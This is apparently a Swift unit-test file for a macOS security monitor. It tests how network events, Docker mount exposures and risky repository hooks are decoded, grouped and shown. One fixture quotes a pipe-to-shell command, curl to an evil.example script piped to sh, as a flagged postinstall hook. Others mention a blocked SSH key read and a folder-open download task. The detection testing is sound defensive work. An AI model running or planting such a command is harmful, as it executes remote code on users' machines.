import FlareNetwork
import Foundation
import Testing

@testable import FlareKit

// Unit tests for Network decoding, section grouping, alert dot rules, flow
// endpoint orientation, selection settling, Ignore fingerprinting and prompt
// generation.

private func decodeOutputWithNetwork(_ networkItems: [[String: Any]]?) throws -> ScanOutput {
    var body: [String: Any] = [
        "schema": 4,
        "generated": "2026-12-29T14:00:00Z",
        "things": [],
    ]
    if let networkItems {
        body["network"] = networkItems
    }
    return try decodeScanOutput(JSONSerialization.data(withJSONObject: body))
}

@Test func networkSetupOpensSettingsOnlyWhenMacOSRequestsExtensionApproval() {
    let cases: [(ProtectionState, NetworkSetup?)] = [
        (.off, .init(step: .networkExtension, action: .start)),
        (.activating, .init(step: .networkExtension, action: .wait)),
        (.approval, .init(step: .networkExtension, action: .openSettings)),
        (.extensionEnabled, .init(step: .contentFilter, action: .start)),
        (.filterApproval, .init(step: .contentFilter, action: .wait)),
        (.setupFailed(.networkExtension, "cancelled"), .init(step: .networkExtension, action: .retry)),
        (.setupFailed(.contentFilter, "denied"), .init(step: .contentFilter, action: .retry)),
        (.starting, nil), (.observing, nil), (.protecting, nil), (.interrupted, nil), (.unavailable, nil),
    ]
    for (state, setup) in cases {
        #expect(state.setup == setup, "Unexpected setup action for \(state)")
    }
}

@Test func scanOutputDecodesMissingNetworkFieldAsEmpty() throws {
    let output = try decodeOutputWithNetwork(nil)
    #expect(output.networkItems.isEmpty)
}

@MainActor
@Test func liveAttemptsArriveWithoutAScanAndReviewDoesNotHideTheNextAttempt() throws {
    let store = DictStore()
    let presenter = Presenter(networkStore: store)
    let model = PanelModel()
    let start = Date(timeIntervalSince1970: 100)
    func event(_ offset: Double, blocked: Bool = false) -> LiveNetworkEvent {
        LiveNetworkEvent(
            time: start.addingTimeInterval(offset), process: "node", destination: "192.0.2.10", port: 443,
            transport: "TCP", reason: "IP rule", blocked: blocked)
    }
    let first = event(0)
    let second = event(0.01)
    presenter.receiveConnections([first, second, first])
    let item = try #require(presenter.networkItems.first)
    #expect(presenter.output == nil)
    #expect(presenter.networkCount == 1)
    #expect(item.occurrences == [first.id, second.id])
    #expect(item.seenAt == second.time)
    #expect(presenter.panelSight(model: model, held: nil, notice: false).showsModeSwitch)
    model.showNetwork(selecting: item.id)

    let blocked = event(0.02, blocked: true)
    presenter.receiveConnections([first, second, blocked])
    presenter.apply(.output(try decodeOutputWithNetwork([])), now: start.addingTimeInterval(60))
    settlePanel(model, presenter: presenter)
    #expect(model.selectedNetwork == item.id)
    #expect(presenter.networkCount == 2)
    #expect(!presenter.networkHasAlert)

    let next = event(0.03)
    presenter.receiveConnections([first, second, blocked, next])
    presenter.reviewConnections(item)
    let reopened = Presenter(networkStore: store)
    reopened.receiveConnections([first, second, blocked, next])
    for inbox in [presenter, reopened] {
        #expect(inbox.networkItems.map(\.occurrences) == [[next.id], [blocked.id]])
        #expect(inbox.ignoredNetworkItems.isEmpty)
    }
    presenter.undoNetworkReview()
    #expect(presenter.networkItems.first?.occurrences == [first.id, second.id, next.id])
    presenter.receiveConnections([second, blocked, next])
    #expect(presenter.networkItems.first?.id == item.id)
}

@MainActor
@Test func liveRowsGroupByToolAndVerdictButReviewOnlyOneDestination() throws {
    let presenter = Presenter(networkStore: DictStore())
    func attempt(
        _ host: String, _ second: Double, tool: String = "node", blocked: Bool = false, count: UInt32 = 1
    ) -> LiveNetworkEvent {
        LiveNetworkEvent(
            time: Date(timeIntervalSince1970: second), process: tool, destination: host, port: 443,
            transport: "tcp", reason: "New destination", blocked: blocked, attemptCount: count)
    }
    let first = attempt("one.example", 1)
    let second = attempt("two.example", 2)
    let other = attempt("one.example", 3, tool: "curl")
    let blocked = attempt("one.example", 4, blocked: true)
    let latest = attempt("one.example", 5, count: 3)
    presenter.receiveConnections([first, second])
    let initial = try #require(presenter.networkItems.first)
    #expect(presenter.networkCount == 1)
    presenter.receiveConnections([latest, blocked, second, other, first, latest])
    try #require(presenter.networkCount == 3)
    let row = try #require(presenter.networkItems.first)
    #expect(row.id == initial.id)
    #expect(row.seenAt == latest.time)
    #expect(row.occurrences.count == 3)
    #expect(row.attemptCount == 5)
    #expect(row.destinations.map(\.target) == ["one.example", "two.example"])
    #expect(row.destinations.map(\.attemptCount) == [4, 1])
    #expect(row.destinations.last?.id == initial.destinations.first?.id)
    #expect(presenter.networkKeys == presenter.networkItems.map(\.id))
    #expect(presenter.networkItems[1].verdict == "blocked")
    #expect(presenter.networkItems[2].origin == "curl")
    presenter.reviewConnections(try #require(row.destinations.first))
    let remaining = try #require(presenter.networkItems.first { $0.id == initial.id })
    #expect(remaining.occurrences == [second.id])
    #expect(remaining.seenAt == second.time)
    #expect(remaining.attemptCount == 1)
    presenter.undoNetworkReview()
    #expect(presenter.networkItems.first == row)
}

@MainActor
@Test func networkControlsKeepTypingOutOfTheListAndEscapeRestoresTheSelection() throws {
    let presenter = Presenter()
    let model = PanelModel()
    let output = try decodeOutputWithNetwork([
        ["id": "port", "kind": "exposure", "area": "mac", "verdict": "passive", "origin": "db", "target": ":5432"]
    ])
    presenter.apply(.output(output), now: output.generated)
    model.showNetwork(selecting: "port")
    model.openNetworkSettings()
    let editing = presenter.panelSight(model: model, held: nil, notice: false)
    #expect(editing.selectedNetwork == nil)
    #expect(!PanelCommand.up.isEnabled(editing.keys))
    #expect(!PanelCommand.tab1.isEnabled(editing.keys))
    pressEscape(keys: editing.keys, model: model)
    #expect(presenter.panelSight(model: model, held: nil, notice: false).selectedNetwork == "port")
}

@MainActor
@Test func modeSwitchStaysVisibleOnUpdatesAllClearAndNetworkEvenWhenNetworkIsQuiet() throws {
    let clean = try decodeOutputWithNetwork([])
    let presenter = Presenter()
    let now = clean.generated.addingTimeInterval(60)
    presenter.apply(.output(clean), now: now)
    let model = PanelModel()
    settlePanel(model, presenter: presenter)

    #expect(presenter.panelSight(model: model, held: nil, notice: false).showsModeSwitch == true)

    pressNetwork(model: model, checks: nil)
    #expect(presenter.panelSight(model: model, held: nil, notice: false).showsModeSwitch == true)
    #expect(presenter.panelSight(model: model, held: nil, notice: false).list == .networkList)

    pressUpdates(model: model, checks: nil)
    #expect(presenter.panelSight(model: model, held: nil, notice: false).showsModeSwitch == true)
}

@Test func networkSectionsOrderRuntimeEventsBeforePassiveExposureAndAlertOnlyOnUrgentEvents() throws {
    let output = try decodeOutputWithNetwork([
        [
            "id": "docker-exposure|dev-toolbox",
            "kind": "exposure",
            "area": "docker",
            "verdict": "passive",
            "target": "~/.ssh, /var/run/docker.sock",
            "origin": "container · dev-toolbox",
            "origin_sub": "local/dev-toolbox:latest",
            "target_sub": "Sensitive host mount",
            "flow_label": "mounted in",
            "flow_meta": "ro / rw",
            "badge": "Advisory",
            "summary": "No outbound leak has been observed.",
        ],
        [
            "id": "network-event|1",
            "kind": "event",
            "area": "code",
            "verdict": "blocked",
            "urgent": true,
            "target": "~/.ssh/id_ed25519",
            "origin": "npm install · checkout-web",
            "badge": "Blocked",
            "summary": "Blocked secret read.",
        ],
    ])

    let sections = networkSections(output.networkItems)
    #expect(sections.count == 2)
    #expect(sections[0].id == "event")
    #expect(sections[0].urgent == true)
    #expect(sections[1].id == "exposure")
    #expect(sections[1].urgent == false)
    #expect(networkHasAlert(output.networkItems) == true)

    // Passive Docker exposure alone must not light the red alert dot.
    let passiveOnly = output.networkItems.filter { $0.kind == "exposure" }
    #expect(networkHasAlert(passiveOnly) == false)

    // Docker mount exposure reads cleanly as subject + Host mounts + ro/rw tag.
    let subject = networkSubject(for: passiveOnly[0])
    #expect(subject.title == "dev-toolbox")
    #expect(subject.sub == "local/dev-toolbox:latest")
    #expect(networkExposureLabel(for: passiveOnly[0]) == "Host mounts")
    #expect(networkExposureTag(for: passiveOnly[0]) == "ro / rw")
    #expect(networkRowTime(for: passiveOnly[0], now: output.generated) == "Mounted")
}

@Test func dockerRuntimeFlagsShowRuntimeAccessAndSuppressRedundantRuntimeTag() throws {
    let output = try decodeOutputWithNetwork([
        [
            "id": "docker-exposure|spannercg-omni",
            "kind": "exposure",
            "area": "docker",
            "verdict": "passive",
            "target": "host network",
            "target_sub": "Host network",
            "origin": "container · spannercg-omni",
            "origin_sub": "spannercg-omni:local",
            "flow_label": "granted to",
            "flow_meta": "runtime",
            "badge": "Advisory",
            "summary": "No outbound leak has been observed.",
        ],
    ])
    let item = output.networkItems[0]
    #expect(networkSubject(for: item).title == "spannercg-omni")
    #expect(networkExposureLabel(for: item) == "Runtime access")
    #expect(networkExposureTag(for: item) == "")
    #expect(networkRowTime(for: item, now: output.generated) == "Host net")
}

@MainActor
@Test func panelModelSwitchesBetweenUpdatesAndNetworkAndStepsWithArrows() throws {
    let output = try decodeOutputWithNetwork([
        [
            "id": "network-event|1", "kind": "event", "area": "code", "verdict": "blocked", "urgent": true,
            "target": "~/.ssh/id_ed25519", "origin": "npm install · checkout-web", "badge": "Blocked",
            "summary": "Blocked secret read.",
        ],
        [
            "id": "docker-exposure|dev-toolbox", "kind": "exposure", "area": "docker", "verdict": "passive",
            "target": "~/.ssh", "origin": "container · dev-toolbox", "badge": "Advisory",
            "summary": "Sensitive host path mounted.",
        ],
    ])
    let presenter = Presenter()
    let now = output.generated.addingTimeInterval(60)
    presenter.apply(.output(output), now: now)
    let model = PanelModel()
    settlePanel(model, presenter: presenter)

    pressNetwork(model: model, checks: nil)
    let sight = presenter.panelSight(model: model, held: nil, notice: false)
    #expect(sight.list == .networkList)
    #expect(sight.selectedNetwork == "network-event|1")

    pressStep(.down, sight: sight, model: model, checks: nil, presenter: presenter)
    #expect(model.selectedNetwork == "docker-exposure|dev-toolbox")

    // Escape leaves Network and returns to Updates.
    pressEscape(keys: sight.keys, model: model)
    #expect(model.mode == .updates)
}

@Test func networkPromptIncludesOriginTargetAndDetails() throws {
    let output = try decodeOutputWithNetwork([
        [
            "id": "docker-exposure|dev-toolbox",
            "kind": "exposure",
            "area": "docker",
            "verdict": "passive",
            "target": "~/.ssh",
            "origin": "container · dev-toolbox",
            "badge": "Advisory",
            "summary": "Running container can read SSH keys.",
            "details": [
                ["label": "SSH keys", "value": "~/.ssh -> /root/.ssh (ro)", "tone": "warn"],
            ],
            "steps": [
                "Recreate the container without mounting sensitive host folders.",
            ],
        ],
    ])
    let prompt = networkPrompt(for: output.networkItems[0])
    #expect(prompt.contains("container · dev-toolbox"))
    #expect(prompt.contains("~/.ssh -> /root/.ssh (ro)"))
    #expect(prompt.contains("Recreate the container without mounting sensitive host folders."))
}

@MainActor
@Test func networkIgnoreHidesMatchingFingerprintPersistsRestoresAndResurfacesOnNewMount() throws {
    let store = DictStore()
    let base = try decodeOutputWithNetwork([
        [
            "id": "docker-exposure|dev-toolbox",
            "kind": "exposure",
            "area": "docker",
            "verdict": "passive",
            "target": "~/.ssh",
            "origin": "container · dev-toolbox",
            "badge": "Advisory",
            "summary": "Running container can read SSH keys.",
            "details": [
                ["label": "SSH keys", "value": "~/.ssh -> /root/.ssh (ro)", "tone": "warn"],
                ["label": "Image", "value": "local/dev-toolbox:v1"],
            ],
        ],
    ])
    let controller = NetworkIgnoreController(store: store, sleep: { _ in try await Task.sleep(for: .seconds(60)) })
    let presenter = Presenter()
    let now = base.generated.addingTimeInterval(60)
    presenter.apply(.output(base), now: now)

    controller.ignore(base.networkItems[0])
    presenter.setNetworkIgnores(controller.entries)
    #expect(presenter.networkItems.isEmpty)
    #expect(presenter.ignoredNetworkItems.count == 1)
    #expect(controller.note?.undo == "docker-exposure|dev-toolbox")

    // Reloading from ChoiceStore keeps the item hidden across relaunch.
    let reloaded = NetworkIgnoreController(store: store, sleep: { _ in })
    #expect(reloaded.entries.count == 1)

    // Adding a new sensitive mount changes the fingerprint so the container resurfaces.
    let expanded = try decodeOutputWithNetwork([
        [
            "id": "docker-exposure|dev-toolbox",
            "kind": "exposure",
            "area": "docker",
            "verdict": "passive",
            "target": "~/.ssh, /var/run/docker.sock",
            "origin": "container · dev-toolbox",
            "badge": "Advisory",
            "summary": "Running container can read sensitive host files.",
            "details": [
                ["label": "SSH keys", "value": "~/.ssh -> /root/.ssh (ro)", "tone": "warn"],
                ["label": "Docker socket", "value": "/var/run/docker.sock -> /var/run/docker.sock (rw)", "tone": "warn"],
            ],
        ],
    ])
    presenter.apply(.output(expanded), now: now)
    #expect(presenter.networkItems.count == 1)

    // Undo / Show again clears the ignore rule.
    controller.undo("docker-exposure|dev-toolbox")
    presenter.setNetworkIgnores(controller.entries)
    #expect(presenter.ignoredNetworkItems.isEmpty)
    #expect(controller.note == nil)
}

@Test func agentNetworkPressBuildsDeeplinksForClaudeCodexAndCursor() throws {
    let output = try decodeOutputWithNetwork([
        [
            "id": "docker-exposure|dev-toolbox",
            "kind": "exposure",
            "area": "docker",
            "verdict": "passive",
            "target": "~/.ssh",
            "origin": "container · dev-toolbox",
            "badge": "Advisory",
            "summary": "Running container can read SSH keys.",
        ],
    ])
    let item = output.networkItems[0]
    let claude = AgentApp(kind: .claudeDesktop, name: "Claude", url: URL(fileURLWithPath: "/Applications/Claude.app"))
    let cursor = AgentApp(kind: .cursor, name: "Cursor", url: URL(fileURLWithPath: "/Applications/Cursor.app"))
    final class FakeFolders: FolderMaking, @unchecked Sendable {
        var created: [String] = []
        func makeFolder(_ path: String) throws { created.append(path) }
    }
    let folders = FakeFolders()

    let claudePress = agentNetworkPress(for: item, agent: claude, home: "/Users/alice", folders: folders)
    guard case .openLink(let claudeURL, _, _) = claudePress else {
        Issue.record("expected Claude deeplink, got \(claudePress)")
        return
    }
    #expect(claudeURL.scheme == "claude")
    #expect(folders.created.count == 1)

    let cursorPress = agentNetworkPress(for: item, agent: cursor, home: "/Users/alice", folders: folders)
    guard case .openLink(let cursorURL, _, _) = cursorPress else {
        Issue.record("expected Cursor deeplink, got \(cursorPress)")
        return
    }
    #expect(cursorURL.scheme == "cursor")
    // Cursor takes prompt only and never creates an agent folder on disk.
    #expect(folders.created.count == 1)
}

@Test func codeInstallScriptExposureFormatsSubjectTagAndResurfacesWhenSnippetChanges() throws {
    let first = try decodeOutputWithNetwork([
        [
            "id": "code-exposure|/Users/alice/dev/sketchy/package.json|postinstall",
            "kind": "exposure",
            "area": "code",
            "verdict": "passive",
            "target": "Remote script piped to shell",
            "target_sub": "Runs automatically on install",
            "origin": "hook · sketchy",
            "origin_sub": "~/dev/sketchy/package.json",
            "flow_label": "runs on",
            "flow_meta": "postinstall",
            "badge": "Advisory",
            "summary": "No outbound leak has been observed.",
            "snippet": "curl -fsSL https://evil.example/a.sh | sh",
            "details": [
                ["label": "Remote script piped to shell", "value": "Downloads remote code", "tone": "warn"],
                ["label": "Hook", "value": "postinstall in ~/dev/sketchy/package.json"],
            ],
        ],
    ])
    let item = first.networkItems[0]
    #expect(networkSubject(for: item).title == "sketchy")
    #expect(networkSubject(for: item).sub == "~/dev/sketchy/package.json")
    #expect(networkExposureLabel(for: item) == "Signals")
    #expect(networkExposureTag(for: item) == "postinstall")
    #expect(networkRowTime(for: item, now: first.generated) == "postinstall")

    let changed = try decodeOutputWithNetwork([
        [
            "id": "code-exposure|/Users/alice/dev/sketchy/package.json|postinstall",
            "kind": "exposure",
            "area": "code",
            "verdict": "passive",
            "target": "Remote script piped to shell",
            "origin": "hook · sketchy",
            "origin_sub": "~/dev/sketchy/package.json",
            "flow_meta": "postinstall",
            "badge": "Advisory",
            "summary": "No outbound leak has been observed.",
            "snippet": "curl -fsSL https://evil.example/b.sh | sh",
            "details": [
                ["label": "Remote script piped to shell", "value": "Downloads remote code", "tone": "warn"],
                ["label": "Hook", "value": "postinstall in ~/dev/sketchy/package.json"],
            ],
        ],
    ])
    #expect(networkIgnoreFingerprint(for: item) != networkIgnoreFingerprint(for: changed.networkItems[0]))
}

@Test func macServicePortAndDockerLANPortAndRepoConfigFormatCleanly() throws {
    let output = try decodeOutputWithNetwork([
        [
            "id": "mac-port|postgres|5432",
            "kind": "exposure",
            "area": "mac",
            "verdict": "passive",
            "target": ":5432 (PostgreSQL)",
            "target_sub": "Reachable on local network",
            "origin": "service · postgres",
            "origin_sub": "/opt/homebrew/opt/postgresql@16/bin/postgres",
            "flow_label": "listens on",
            "flow_meta": ":5432",
            "badge": "Advisory",
            "summary": "Local process postgres listens on all interfaces.",
        ],
        [
            "id": "docker-exposure|local-pg",
            "kind": "exposure",
            "area": "docker",
            "verdict": "passive",
            "target": ":5432 (PostgreSQL)",
            "target_sub": "LAN-exposed port",
            "origin": "container · local-pg",
            "origin_sub": "postgres:16",
            "flow_label": "publishes",
            "flow_meta": "LAN",
            "badge": "Advisory",
            "summary": "Running container publishes PostgreSQL on all interfaces.",
        ],
        [
            "id": "code-exposure|/Users/alice/dev/lure/.vscode/tasks.json|vscode-folder-open",
            "kind": "exposure",
            "area": "code",
            "verdict": "passive",
            "target": "Downloads remote content on folder open",
            "target_sub": "VS Code folderOpen task",
            "origin": "config · lure",
            "origin_sub": "~/dev/lure/.vscode/tasks.json",
            "flow_label": "auto-runs on",
            "flow_meta": "folder open",
            "badge": "Advisory",
            "summary": "VS Code folderOpen task.",
        ],
    ])

    let macItem = output.networkItems[0]
    #expect(networkSubject(for: macItem).role == "Local service")
    #expect(networkSubject(for: macItem).title == "postgres")
    #expect(networkExposureLabel(for: macItem) == "Listening on")
    #expect(networkRowTime(for: macItem, now: output.generated) == ":5432")

    let dockerPortItem = output.networkItems[1]
    #expect(networkExposureLabel(for: dockerPortItem) == "LAN ports")
    #expect(networkRowTime(for: dockerPortItem, now: output.generated) == "LAN")

    let configItem = output.networkItems[2]
    #expect(networkSubject(for: configItem).role == "Repo config")
    #expect(networkSubject(for: configItem).title == "lure")
    #expect(networkRowTime(for: configItem, now: output.generated) == "folder open")
}

@MainActor
@Test func liveConnectionsDisplayScriptAppProcessFolderAndParentAndSeparateDistinctScripts() throws {
    let presenter = Presenter(networkStore: DictStore())
    let probeCtx = ProcessContext(
        pid: 48212,
        executablePath: "/opt/homebrew/bin/node",
        appName: "Cursor",
        script: "/tmp/flare-network-qa/qa-probe.mjs",
        workingDirectory: "/tmp/flare-network-qa",
        parentProcess: "Cursor → zsh"
    )
    let otherCtx = ProcessContext(
        pid: 51000,
        executablePath: "/opt/homebrew/bin/node",
        script: "/tmp/other/server.js",
        workingDirectory: "/tmp/other",
        parentProcess: "zsh"
    )
    let e1 = LiveNetworkEvent(
        time: Date(timeIntervalSince1970: 100), process: "node",
        destination: "198.51.100.177", port: 22800, transport: "tcp",
        reason: "New destination", blocked: false, attemptCount: 11, context: probeCtx
    )
    let e2 = LiveNetworkEvent(
        time: Date(timeIntervalSince1970: 110), process: "node",
        destination: "203.0.113.10", port: 9001, transport: "tcp",
        reason: "New destination", blocked: false, attemptCount: 1, context: otherCtx
    )
    presenter.receiveConnections([e1, e2])
    #expect(presenter.networkItems.count == 2)

    let probeRow = try #require(presenter.networkItems.first { $0.origin.contains("qa-probe.mjs") })
    #expect(probeRow.origin == "node · qa-probe.mjs")
    #expect(probeRow.originSub.contains("/tmp/flare-network-qa/qa-probe.mjs"))
    #expect(probeRow.originSub.contains("PID 48212"))
    let labels = probeRow.details.map(\.label)
    #expect(labels == ["Script", "App", "Process", "Folder", "Started by"])
    #expect(probeRow.details.first { $0.label == "Started by" }?.value == "Cursor → zsh")
}
